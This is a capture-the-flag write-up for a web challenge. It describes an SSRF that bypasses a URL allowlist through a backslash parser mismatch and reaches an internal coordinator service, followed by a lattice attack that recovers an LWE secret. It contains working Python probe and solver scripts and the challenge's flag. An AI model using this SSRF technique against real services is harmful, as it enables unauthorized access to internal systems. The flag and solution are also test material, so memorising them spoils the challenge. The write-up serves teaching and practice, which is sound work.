# Writeup — Clearloom (Web, 452 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Web / Clearloom — 452 pts, 157 solves · [`../description.md`](../description.md)
- **Handout:** [`../files/`](../files) (1 file)
- **Local instance:** `http://127.0.0.1:8001` (the original ran on `:7000`) — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Web/Clearloom/recreate/server" && python3 server.py`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

Advertisers see noisy conversion totals, but the internal coordinator has a sealed house benchmark.

## Solution

The front door blocked the literal operator path, but `/api/v2/%6fperator/attestations/import` reached Flask. Its registry URL check used `urlparse().hostname`. A backslash before `@registry.clearloom-attest.example` passed that allowlist while Python `requests` normalized the actual destination to internal `coord:8002`. This gave a POST-only SSRF.

Posting to the coordinator's `/attestations/reconcile` route exposed the hidden `attestation_verify` mode. With subject `house_benchmark` it returned a bundle of 130 noisy linear rows and a sealed flag. A weighted lattice embedding from the first 50 rows, LLL and BKZ-25 recovered the ternary secret. All 130 residuals were within the advertised error bound of 16, and ChaCha20-Poly1305 authenticated the plaintext flag.

**Process**

1. Register as an advertiser. The edge blocks the literal operator import route, but encoding its first `o` as `%6f` reaches the Flask handler.
2. The import handler validates `urlparse().hostname` against registry names, while `requests` normalizes backslashes differently. A URL with `coord:8002\@registry.clearloom-attest.example` passes the allowlist but sends the POST to internal `coord:8002`. Confirm this with the coordinator's ordinary `/aggregate` response.
3. Probe the coordinator route shape. `POST /attestations/reconcile` returns a `supported_modes` error; mode `attestation_verify` requires a subject. Subject `house_benchmark` returns 130 noisy linear rows and a sealed flag.
4. The bundle has dimension 100, modulus 1,048,583, ternary secret and error bound 16. Use a weighted primal lattice on 50 rows, then LLL and BKZ-25. Check the recovered secret against all 130 rows; every residual is within 16.
5. Derive the sealing key as specified in the supplied code and require ChaCha20-Poly1305 authentication. Submit only the authenticated plaintext flag.

Uses the encoded import route to test the URL parser mismatch and reach the internal coordinator.

```python
"""Targeted Clearloom SSRF probe. Keep credentials and responses in memory."""

import http.cookiejar
import json
import re
import secrets
import urllib.error
import urllib.request


BASE = "http://136.71.2.216:7000"
IMPORT = "/api/v2/%6fperator/attestations/import"
ALLOW = "registry.clearloom-attest.example"


class Lab:
    def __init__(self):
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
        )
        self.last = None
        self.username = "freshsol_" + secrets.token_hex(8)
        self.password = secrets.token_urlsafe(24)
        self.call("/api/v2/register", {"username": self.username,
                                        "password": self.password})
        self.call("/api/v2/login", {"username": self.username,
                                     "password": self.password})

    def call(self, path, data):
        req = urllib.request.Request(
            BASE + path,
            data=json.dumps(data).encode(),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        try:
            response = self.opener.open(req, timeout=15)
        except urllib.error.HTTPError as exc:
            response = exc
        raw = response.read(2_000_000)
        try:
            parsed = json.loads(raw)
        except (ValueError, UnicodeError):
            parsed = None
        self.last = (response.status, parsed, raw)
        self._summary(path, response.status, parsed, raw)
        return parsed

    @staticmethod
    def _summary(path, status, parsed, raw):
        label = path if path != IMPORT else "import"
        print(label, "status", status, "bytes", len(raw))
        if isinstance(parsed, dict):
            print(" outer keys:", sorted(parsed.keys()))
            err = parsed.get("error")
            if isinstance(err, str) and re.fullmatch(r"[a-z][a-z0-9_]{0,60}", err):
                print(" error:", err)
            print(" registry status:", parsed.get("status_code"))
            inner = parsed.get("registry_response")
            if isinstance(inner, dict):
                print(" registry keys:", sorted(inner.keys()))
                inner_err = inner.get("error")
                if isinstance(inner_err, str) and re.fullmatch(r"[a-z][a-z0-9_]{0,60}", inner_err):
                    print(" registry error:", inner_err)
            elif isinstance(inner, list):
                print(" registry list length:", len(inner))

    def registry(self, url, payload=None):
        return self.call(IMPORT, {"url": url, "payload": payload})

    def coord(self, path, payload=None):
        assert path.startswith("/") and ".." not in path
        url = f"http://coord:8002\\@{ALLOW}/..{path}"
        return self.registry(url, payload)


lab = Lab()
```

Solves the ternary LWE instance recovered through the internal service.

```python
#!/usr/bin/env python3
"""Recover Clearloom's ternary LWE secret using a weighted primal embedding."""
import json
import os
from pathlib import Path
import subprocess
import sys
import time

from fpylll import IntegerMatrix, LLL, BKZ

sys.path.insert(0, str(Path(__file__).parent / "mythos_handout" / "clearloom"))
from attest_seal import unseal

ROOT = Path(__file__).parent
bundle = json.loads((ROOT / "freshsol_source_bundle.json").read_text())
A, b, n, q = bundle["A"], bundle["b"], bundle["n"], bundle["q"]
assert len(A) == len(b) == bundle["m"] and all(len(row) == n for row in A)
assert bundle["e_bound"] == 16 and bundle["scheme"] == "lwe"

def score(secret):
    residuals = []
    for row, bi in zip(A, b):
        e = (bi - sum(a*s for a,s in zip(row,secret))) % q
        if e > q//2: e -= q
        residuals.append(e)
    return max(map(abs,residuals)), sum(e*e for e in residuals)

def save_and_submit(secret):
    flag = unseal(secret, bundle["sealed_flag"]["ct"], bundle["sealed_flag"]["tag"])
    if flag is None: return False
    print("AEAD verified, max residual", score(secret)[0], flush=True)
    path = ROOT / "mythos_recovered_flag.secret"
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
    with os.fdopen(fd, "wb") as f: f.write(flag + b"\n")
    policy = subprocess.run([sys.executable, str(ROOT.parent.parent / "submission_policy.py"), "--dir", str(ROOT)], capture_output=True, text=True)
    print("submission policy", policy.returncode, policy.stdout.strip(), flush=True)
    if policy.returncode: return True
    result = subprocess.run([str(ROOT.parent.parent.parent.parent / "ctf-helper"), "submit", "-d", str(ROOT), "--flag", flag.decode()], capture_output=True, text=True)
    print("submission", result.returncode, result.stdout.strip(), result.stderr.strip(), flush=True)
    return True

def solve(m, omega, tau, block):
    dim = n+m+1
    rows = []
    for j in range(n):
        row = [0]*dim; row[j] = omega
        for i in range(m): row[n+i] = A[i][j]
        rows.append(row)
    for i in range(m):
        row = [0]*dim; row[n+i] = q; rows.append(row)
    row = [0]*dim
    for i in range(m): row[n+i] = b[i]
    row[-1] = tau; rows.append(row)
    mat = IntegerMatrix.from_matrix(rows)
    print("LLL",m,omega,tau,dim,flush=True)
    t=time.time(); LLL.reduction(mat,delta=.99); print("LLL done",round(time.time()-t,2),flush=True)
    if scan(mat,omega,tau):return True
    if block:
        print("BKZ",block,flush=True)
        t=time.time(); BKZ.reduction(mat,BKZ.Param(block_size=block,max_loops=8)); print("BKZ done",round(time.time()-t,2),flush=True)
        if scan(mat,omega,tau):return True
    return False

def scan(mat,omega,tau):
    for k in range(mat.nrows):
        z=int(mat[k,mat.ncols-1])
        if abs(z)!=tau:continue
        sign=-1 if z>0 else 1
        vals=[sign*int(mat[k,j]) for j in range(n)]
        if any(v%omega for v in vals):continue
        secret=[v//omega for v in vals]
        if any(s not in (-1,0,1) for s in secret):continue
        err,ss=score(secret)
        print("candidate row",k,"err",err,"ss",ss,flush=True)
        if err<=16 and save_and_submit(secret):return True
    return False

if __name__ == "__main__":
    for m,omega,tau,block in [(50,12,12,25),(65,12,12,30),(80,12,12,35)]:
        if solve(m,omega,tau,block):sys.exit(0)
    sys.exit("no secret recovered")
```

**Flag:** `flag{th3_cl34n_r00m_w4s_n3v3r_cl34n}`
